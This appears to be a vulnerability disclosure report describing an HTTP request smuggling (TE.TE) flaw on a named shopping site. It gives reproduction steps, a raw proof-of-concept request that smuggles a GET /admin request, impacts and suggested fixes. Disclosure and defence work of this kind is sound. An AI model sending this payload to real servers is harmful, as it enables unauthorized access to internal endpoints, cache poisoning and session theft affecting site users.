## Summary
An HTTP Request Smuggling vulnerability (TE.TE variant) was identified at `https://www.lenshub.shop/`. By obfuscating the `Transfer-Encoding` header (e.g., appending a space before the colon), the front-end and back-end servers disagree on header parsing. This allows an attacker to desynchronize the request stream, potentially poisoning caches, hijacking user sessions, or bypassing security controls.

## Steps to Reproduce
1. Send a crafted HTTP/1.1 request to the target with an obfuscated `Transfer-Encoding` header:
   - Use `Transfer-Encoding : chunked` (note the space before the colon).
   - Include a second, legitimate `Transfer-Encoding: chunked` header.
   - Embed a smuggled prefix request body (e.g., `0\r\n\r\nGET /admin HTTP/1.1\r\nHost: internal`).
2. Observe that the front-end server processes the obfuscated header as valid, while the back-end ignores it and uses the second header, causing a desync.
3. Send a follow-up request from a victim client; it will be appended to the smuggled prefix, exposing sensitive internal endpoints or cache poisoning.

## Impact
- **Cache Poisoning**: Attacker can inject malicious content into cached responses, serving it to other users.
- **Session Hijacking**: Smuggled requests can steal authentication tokens or perform actions on behalf of victims.
- **Bypass Security Controls**: WAF, rate limiting, or access controls can be circumvented by splitting requests across connections.
- **Data Exposure**: Internal endpoints (e.g., `/admin`, `/api/internal`) may become accessible.

## Proof of Concept (payload in code block)
```http
POST / HTTP/1.1
Host: www.lenshub.shop
Content-Length: 4
Transfer-Encoding : chunked
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: internal
```
*Note: The smuggled request (starting with `GET /admin`) will be processed by the back-end as a separate request, while the front-end sees it as part of the original body.*

## Suggested Fix
1. **Strict Header Validation**: Reject any request with multiple `Transfer-Encoding` headers or malformed variants (e.g., extra spaces, tabs, or line breaks).
2. **Normalize Headers**: Strip or canonicalize all `Transfer-Encoding` headers before processing.
3. **Use HTTP/2**: HTTP/2 eliminates header ambiguity by using a binary framing protocol, preventing smuggling via header obfuscation.
4. **Disable Keep-Alive for HTTP/1.1**: If HTTP/2 is not feasible, disable connection reuse to limit desync impact.

## Severity Justification
**High** – HTTP Request Smuggling can lead to cache poisoning, session hijacking, and bypass of security controls, affecting multiple users and potentially exposing internal infrastructure. The attack requires no authentication and can be executed with a single crafted request, making it highly exploitable.